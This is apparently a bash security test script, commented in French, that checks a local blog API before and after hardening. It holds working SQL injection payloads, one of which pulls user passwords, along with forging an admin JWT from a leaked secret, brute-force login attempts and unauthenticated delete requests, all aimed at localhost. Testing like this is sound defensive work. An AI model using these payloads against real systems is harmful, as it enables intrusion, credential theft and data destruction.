#!/bin/bash
# Usage: tests.sh <backend_dir> <label>
DIR=$1; LABEL=$2; B=http://127.0.0.1:5100/api
echo "##### $LABEL #####"
pkill -f "node server.js" 2>/dev/null; sleep 1
(cd "$DIR" && env DB_HOST=127.0.0.1 DB_USER=root DB_PASSWORD=password DB_NAME=blog JWT_SECRET=$( [ "$LABEL" = "SECURE" ] && echo "$(grep ^JWT_SECRET "$DIR/.env" | cut -d= -f2)" || echo supersecretkey) FRONTEND_ORIGIN=http://localhost:4000 node server.js > /tmp/srv-$LABEL.log 2>&1 &)
for i in $(seq 1 20); do curl -s -o /dev/null $B/articles && break; sleep 1; done
j(){ curl -s -m 10 -w "  [HTTP %{http_code}]" "$@"; echo; }
echo "T1 SQLi recherche (UNION vers users):"
j -X POST $B/articles/search -H 'Content-Type: application/json' -d "{\"title\":\"x' UNION SELECT id,username,password,id,created_at FROM users-- -\"}" | cut -c1-300
echo "T2 SQLi commentaire sans compte (ligne injectée):"
j -X POST $B/articles/1/comments -H 'Content-Type: application/json' -d "{\"content\":\"x'), (1, 1, 'INJECTED')-- -\",\"user_id\":1}"
echo "T3 Liste des utilisateurs sans authentification:"
j $B/users | cut -c1-200
echo "T4 Élévation de privilège (anonyme, role=admin):"
j -X PUT $B/users/2 -H 'Content-Type: application/json' -d '{"username":"user","email":"user@example.com","password":"user","role":"admin"}'
echo "T5 Login: mot de passe renvoyé dans la réponse ?"
j -X POST $B/auth/login -H 'Content-Type: application/json' -d '{"email":"admin@example.com","password":"admin"}' | cut -c1-260
echo "T6 Forge d'un token admin avec la clé trouvée dans le dépôt (supersecretkey) puis suppression d'article:"
TOKEN=$(node -e "console.log(require('$DIR/node_modules/jsonwebtoken').sign({id:2,role:'admin'},'supersecretkey'))")
j -X DELETE $B/articles/2 -H "Authorization: Bearer $TOKEN"
echo "T7 Brute force : 6 tentatives de connexion"
for i in 1 2 3 4 5 6; do curl -s -o /dev/null -w "%{http_code} " -X POST $B/auth/login -H 'Content-Type: application/json' -d '{"email":"admin@example.com","password":"mauvais"}'; done; echo
echo "T8 Suppression de commentaire sans authentification (commentaire id 1):"
j -X DELETE $B/comments/1
pkill -f "node server.js" 2>/dev/null; sleep 1
